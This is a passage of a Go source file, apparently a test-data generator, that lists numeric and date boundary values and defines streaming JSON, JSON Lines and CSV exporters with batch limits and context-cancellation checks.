			time.Date(2038, 1, 19, 3, 14, 7, 0, time.UTC),
			time.Date(9999, 12, 31, 23, 59, 59, 0, time.UTC),
		},
		NumericInt64: []int64{
			0,
			-1,
			1,
			math.MinInt32,
			math.MaxInt32,
			math.MinInt64,
			math.MaxInt64,
		},
		NumericFloat64: []float64{
			0.0,
			-0.0,
			1e-12,
			-1e-12,
			math.SmallestNonzeroFloat64,
			math.MaxFloat64,
		},
	}
}

// Streaming Zero-Buffering Exporters

// StreamJSON streams a JSON array of count items directly to w without buffering the full slice in memory.
func StreamJSON[T any](ctx context.Context, w io.Writer, count int, gen func(seq int) (T, error)) error {
	if w == nil || gen == nil {
		return ErrInvalidConfig
	}
	if count < 0 || count > DefaultMaxBatchSize*10 {
		return ErrBatchLimitExceeded
	}
	if _, err := io.WriteString(w, "[\n"); err != nil {
		return err
	}
	for i := 0; i < count; i++ {
		if ctx != nil && (i&63 == 0) {
			if err := ctx.Err(); err != nil {
				return err
			}
		}
		item, err := gen(i + 1)
		if err != nil {
			return err
		}
		raw, err := json.Marshal(item)
		if err != nil {
			return err
		}
		prefix := "  "
		suffix := ",\n"
		if i == count-1 {
			suffix = "\n"
		}
		if _, err := io.WriteString(w, prefix); err != nil {
			return err
		}
		if _, err := w.Write(raw); err != nil {
			return err
		}
		if _, err := io.WriteString(w, suffix); err != nil {
			return err
		}
	}
	_, err := io.WriteString(w, "]\n")
	return err
}

// StreamJSONLines streams count newline-delimited JSON (NDJSON / JSONL) records directly to w.
func StreamJSONLines[T any](ctx context.Context, w io.Writer, count int, gen func(seq int) (T, error)) error {
	if w == nil || gen == nil {
		return ErrInvalidConfig
	}
	if count < 0 || count > DefaultMaxBatchSize*10 {
		return ErrBatchLimitExceeded
	}
	enc := json.NewEncoder(w)
	enc.SetEscapeHTML(false)
	for i := 0; i < count; i++ {
		if ctx != nil && (i&63 == 0) {
			if err := ctx.Err(); err != nil {
				return err
			}
		}
		item, err := gen(i + 1)
		if err != nil {
			return err
		}
		if err := enc.Encode(item); err != nil {
			return err
		}
	}
	return nil
}

// StreamCSV streams a header row (when non-empty) followed by count CSV rows directly to w.
func StreamCSV(ctx context.Context, w io.Writer, headers []string, count int, rowGen func(seq int) ([]string, error)) error {
	if w == nil || rowGen == nil {
		return ErrInvalidConfig
	}
	if count < 0 || count > DefaultMaxBatchSize*10 {
		return ErrBatchLimitExceeded
	}
	cw := csv.NewWriter(w)
	if len(headers) > 0 {
		if err := cw.Write(headers); err != nil {
			return err
		}
	}
	for i := 0; i < count; i++ {
		if ctx != nil && (i&63 == 0) {
			if err := ctx.Err(); err != nil {
				return err
			}
		}
		row, err := rowGen(i + 1)
		if err != nil {
			return err
		}
		if err := cw.Write(row); err != nil {
			return err
		}
		if i&255 == 255 {
			cw.Flush()
			if err := cw.Error(); err != nil {
				return err
			}
		}
	}
	cw.Flush()
	return cw.Error()
}
